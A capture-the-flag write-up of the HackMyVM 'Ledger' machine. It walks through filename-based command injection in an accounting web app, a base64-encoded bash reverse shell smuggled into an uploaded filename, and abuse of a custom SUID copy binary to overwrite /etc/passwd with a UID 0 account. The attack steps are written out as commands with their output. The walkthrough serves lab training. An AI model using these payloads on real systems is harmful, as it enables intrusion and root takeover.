---
title: "HackMyVM - Ledger Writeup"
date: 2026-12-22T16:07:43+05:30
description: "HackMyVM Ledger writeup covering filename-based command injection, reverse shell access, and SUID binary exploitation for root privilege escalation."
summary: "Exploited OS command injection in a ledger import feature through a crafted filename to obtain a www-data reverse shell. Discovered a custom SUID root file-copy binary with unrestricted source and destination paths, abused it to overwrite /etc/passwd, and created a UID 0 account to gain root access."
platform: "hackmyvm"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Ledger.png"
tags: ["linux", "nmap", "python", "werkzeug", "file-upload", "filename-injection", "command-injection", "os-command-injection", "reverse-shell", "www-data", "suid", "custom-binary", "arbitrary-file-overwrite", "etc-passwd", "privilege-escalation", "root"]
skills: ["Network Discovery", "Nmap", "Web Application Enumeration", "Filename Injection", "OS Command Injection", "Reverse Shell", "Linux SUID Enumeration", "Source Code Analysis", "Linux System File Manipulation", "Password Hash Generation", "Linux Privilege Escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="Ledger" src="/images/writeups/hackmyvm/Ledger.png" />

Ledger is a Linux machine featuring a vulnerable accounting web application and a custom SUID binary. OS command injection through an uploaded filename provides remote command execution and an initial shell as `www-data`. Further enumeration reveals a root-owned SUID file-copy utility that accepts unrestricted source and destination paths. Abusing this binary to overwrite `/etc/passwd` with a custom UID 0 account provides a direct path to root.

The attack chain moves from web enumeration → malicious filename upload → OS command injection → www-data reverse shell → custom SUID binary analysis → arbitrary `/etc/passwd` overwrite → UID 0 account → root.

### Key Vulnerabilities

- `OS command injection` through user-controlled uploaded filenames in the ledger import functionality.
- Insufficient filename and file-extension validation allows crafted uploads to reach vulnerable command-processing logic.
- Custom SUID root binary `ledger-archiver` accepts unrestricted source and destination file paths.
- The binary allows privileged overwriting of sensitive system files, including `/etc/passwd`, enabling arbitrary UID 0 account creation and root access.

## 🔎 Enumeration

### Network Discovery

First, scan the local network to identify active hosts using `arp-scan`.

```bash
sudo arp-scan --localnet
```

**output:**

```text
$ sudo arp-scan  --localnet                         
Interface: eth0, type: EN10MB, MAC: 00:0c:29:8d:a8:e2, IPv4: 192.168.29.56
WARNING: Cannot open MAC/Vendor file ieee-oui.txt: Permission denied
WARNING: Cannot open MAC/Vendor file mac-vendor.txt: Permission denied
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.29.1    ac:10:07:a3:0a:57       (Unknown)
192.168.29.67   da:66:f6:a0:42:e1       (Unknown: locally administered)
192.168.29.85   08:00:27:b8:6e:4a       (Unknown)
192.168.29.82   ce:7a:ba:e4:c2:a0       (Unknown: locally administered)

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.869 seconds (136.97 hosts/sec). 4 responded
```

The target machine was identified at `192.168.29.85`.

### Port Scanning

Next, scan the target to identify open ports and running services using Nmap.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.85
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.85
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-21 03:16 -0800
Nmap scan report for 192.168.29.85
Host is up (0.0061s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
5000/tcp open  http    (Python 3.13.5)
|_http-title: SimpleLedger \xE2\x80\x94 Internal Accounting
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
MAC Address: 08:00:27:B8:6E:4A (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.00 seconds
```

The target exposes two services:

- `Port 22`: SSH
- `Port 5000`: HTTP application running on `Werkzeug` and `Python 3.13.5`

### Web Application Enumeration

Open the web application in a browser:

```text
http://192.168.29.85:5000
```

<img width="1918" height="857" alt="Screenshot_2026-12-21_03_45_53" src="https://github.com/user-attachments/assets/02d8beb0-97e5-4d57-927c-48874bb4c45d" />

The application presents a **SimpleLedger Internal Accounting Portal**.

It includes an import feature that allows users to upload `CSV` files containing financial transactions to be merged into the general journal.

At the bottom of the page, the application identifies its components: `hledger 1.32.3 · simpleledger-web build 0.9`

Further testing revealed that the application was vulnerable to `OS Command Injection through the uploaded file's name`.

The application also failed to properly validate the uploaded file extension, allowing a specially crafted filename to reach the vulnerable processing logic.


## 💉 Confirming OS Command Injection

To verify the vulnerability, create a file with a filename containing shell commands.

```bash
echo test > 'whoami;id;'
```

**Output:**

```text                                                                                                                  
┌──(arc㉿arc)-[~/Lab/hackmyvm]
└─$ echo test > 'whoami;id;'                                                                                                                    
┌──(arc㉿arc)-[~/Lab/hackmyvm]
└─$ cat whoami\;id\; 
test
```

Upload this file through the application's transaction import feature.
<img width="1918" height="938" alt="Screenshot_2026-12-21_04_15_31" src="https://github.com/user-attachments/assets/7af74409-dc36-4825-989f-1e112d9d5e94" />
The response displays the command output:
<img width="1078" height="1778" alt="Screenshot_2026-12-21_04_16_53" src="https://github.com/user-attachments/assets/8364b1ed-a09b-4a7f-9aaa-99a8c69e29cd" />

This confirms that the application executes commands derived from the uploaded filename, resulting in OS command injection and command execution as `www-data`.

## 🐚 Initial Access

### Obtaining a Reverse Shell

Encode the reverse shell command using Base64.

```bash
echo -e "bash -i > /dev/tcp/192.168.29.56/443 0>&1" | base64
```

Encoded payload:

```text
YmFzaCAtaSA+IC9kZXYvdGNwLzE5Mi4xNjguMjkuNTYvNDQzIDA+JjEK
```

Create a specially crafted filename that decodes and executes the payload.

```bash
touch 'whoami;echo YmFzaCAtaSA+IC9kZXYvdGNwLzE5Mi4xNjguMjkuNTYvNDQzIDA+JjEK | base64 -d |bash'
```

Start a reverse shell listener on port 443.

```bash
penelope -p 443
```

Upload the crafted file through the web application's import functionality.
<img width="1918" height="938" alt="Screenshot_2026-12-21_04_24_16" src="https://github.com/user-attachments/assets/2dcc2fac-f83b-4f7a-80dc-34961a19ea58" />


The listener receives a reverse shell from the target.

```text
[New Reverse Shell] => ledger 192.168.29.85 Linux-x86_64
www-data(33)
```

**Output:**

```text
$ penelope -p 443
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => ledger 192.168.29.85 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/ledger~192.168.29.85-Linux-x86_64/2026_12_21-04_24_19-089-www-data(33).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@ledger:~/simpleledger$ id ; whoami ; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
ledger
www-data@ledger:~/simpleledger$ 

```

We now have shell access to the target as `www-data`.

## 👑 Privilege Escalation

### Enumerating Local Users

Check the local users with interactive shells.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
www-data@ledger:~$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
finance:x:1001:1001::/home/finance:/bin/bash
www-data@ledger:~$ 
```

The system contains a user named `finance`, in addition to `root`.

### Finding SUID Binaries

Search for files with the SUID permission bit enabled.

```bash
find / -type f -perm -4000 2>/dev/null
```

**Output:**

```text
www-data@ledger:~$ find / -type f -perm -4000 2>/dev/null 
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/chfn
/usr/bin/umount
/usr/bin/su
/usr/local/bin/ledger-archiver
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
www-data@ledger:~$ 
```

The binary `/usr/local/bin/ledger-archiver` stands out because it is a custom SUID executable.

### Analyzing the Custom Binary

Run the binary to identify its expected arguments.

```bash
/usr/local/bin/ledger-archiver
```

**Output:**

```text
www-data@ledger:~$ /usr/local/bin/ledger-archiver
Usage: /usr/local/bin/ledger-archiver <source-file> <destination-file>
Archive a ledger file into the protected backup store.
www-data@ledger:~$ 
```

The program accepts two arguments:

- Source file
- Destination file

Further enumeration reveals its source code at `/opt/ledger-archiver/ledger-archiver.c`.

```bash
cat /opt/ledger-archiver/ledger-archiver.c
```

Source code:

```c
/*
 * ledger-archiver - archive (copy) a ledger file into the protected backup store.
 *
 * The backup storage lives under a root-owned directory, so this helper is
 * installed setuid root in order to read the source and write the destination
 * with root privileges.
 *
 * Usage: ledger-archiver <source-file> <destination-file>
 *
 * Build: gcc -o ledger-archiver ledger-archiver.c
 *        chown root:root ledger-archiver
 *        chmod 4755 ledger-archiver
 */
#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>

int main(int argc, char **argv) {
    if (argc != 3) {
        fprintf(stderr, "Usage: %s <source-file> <destination-file>\n", argv[0]);
        fprintf(stderr, "Archive a ledger file into the protected backup store.\n");
        return 1;
    }

    int fd_in = open(argv[1], O_RDONLY);
    if (fd_in < 0) {
        perror("open source");
        return 1;
    }

    int fd_out = open(argv[2], O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd_out < 0) {
        perror("open destination");
        close(fd_in);
        return 1;
    }

    char buf[4096];
    ssize_t n;
    while ((n = read(fd_in, buf, sizeof(buf))) > 0) {
        if (write(fd_out, buf, n) != n) {
            perror("write");
            close(fd_in);
            close(fd_out);
            return 1;
        }
    }

    close(fd_in);
    close(fd_out);
    printf("Archived %s -> %s\n", argv[1], argv[2]);
    return 0;
}
```

**Understanding the Vulnerability:** 

This program is used to copy data from a source file to a destination file using Linux system calls. It first checks whether the user has provided the correct filenames through command-line arguments. 
The `open()` function opens the source file in read-only mode and creates or opens the destination file in write mode. A 4096-byte buffer is used to temporarily store the data. 
The `read()` function reads data from the source file, and the `write()` function copies that data into the destination file in chunks until the entire file is copied. 
If any error occurs, `perror()` displays the error message. Finally, the `close()` function closes both files, and `printf()` displays a success message indicating that the file has been copied successfully.

The critical security issue is that the program accepts **arbitrary source and destination paths without restricting access to sensitive system files**.

Since the binary is installed with SUID root permissions, it executes with elevated privileges.

This allows a low-privileged user to overwrite files such as `/etc/passwd`, potentially creating a new account with UID 0.

### Escalating to Root

Generate a password hash using OpenSSL.

```bash
openssl passwd -1 123456
```

**Output:**

```text
€$ openssl passwd -1 123456
$1$o8J5JfAd$6pr.iYKvhBZcAC/YZaflj1
```

Copy the original `/etc/passwd` file to `/tmp`.

```bash
cp /etc/passwd /tmp/passwd
```

Append a new user entry with UID 0 and GID 0.

```bash
echo 'zer0arc4:<HASH>:0:0:root:/root:/bin/bash' >> /tmp/passwd
```

Verify the modified file.

```text
www-data@ledger:~$ echo -e 'zer0arc4:$1$o8J5JfAd$6pr.iYKvhBZcAC/YZaflj1:0:0:root:/root:/bin/bash' >> /tmp/passwd 
www-data@ledger:~$ cat /tmp/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
finance:x:1001:1001::/home/finance:/bin/bash
zer0arc4:$1$o8J5JfAd$6pr.iYKvhBZcAC/YZaflj1:0:0:root:/root:/bin/bash
www-data@ledger:~$ 
```

Now use the SUID binary to overwrite `/etc/passwd` with the modified copy.

```bash
/usr/local/bin/ledger-archiver /tmp/passwd /etc/passwd
```

**Output:**

```text
www-data@ledger:~$ /usr/local/bin/ledger-archiver /tmp/passwd /etc/passwd
Archived /tmp/passwd -> /etc/passwd
www-data@ledger:~$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
finance:x:1001:1001::/home/finance:/bin/bash
zer0arc4:$1$o8J5JfAd$6pr.iYKvhBZcAC/YZaflj1:0:0:root:/root:/bin/bash
www-data@ledger:~$ 
```

The new account has been successfully added to the system.

Switch to the newly created account.

```bash
su - zer0arc4
```

Password: `123456`

**Output:**

```text
www-data@ledger:~$ su - zer0arc4
Password: 
root@ledger:~# id ; who
who     whoami  
root@ledger:~# id ; whoami ; hostname
uid=0(root) gid=0(root) groups=0(root)
root
ledger
root@ledger:~#
```

We have successfully escalated from `www-data` to root.

## 🏁 Flags

### User Flag

```bash
cat /home/finance/user.txt
```

```text
root@ledger:~# cat /home/finance/user.txt 
HMV{user-8b04d5e3775d298e78455e**********}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
root@ledger:~# cat /root/root.txt 
HMV{root-9726255eec083aa56dc044**********}
```


## 🚀 Key Takeaways

- File uploads must validate both file content and filename, rather than relying only on extensions.
- User-controlled filenames should never be passed into shell commands without safe handling.
- SUID binaries must restrict file access and validate user-supplied paths.
- A privileged file-copy utility should not permit unrestricted overwriting of critical system files.
- Avoid installing custom SUID programs unless their privileged operations are strictly necessary and securely implemented.

**Learn → Break → Defend → Repeat**
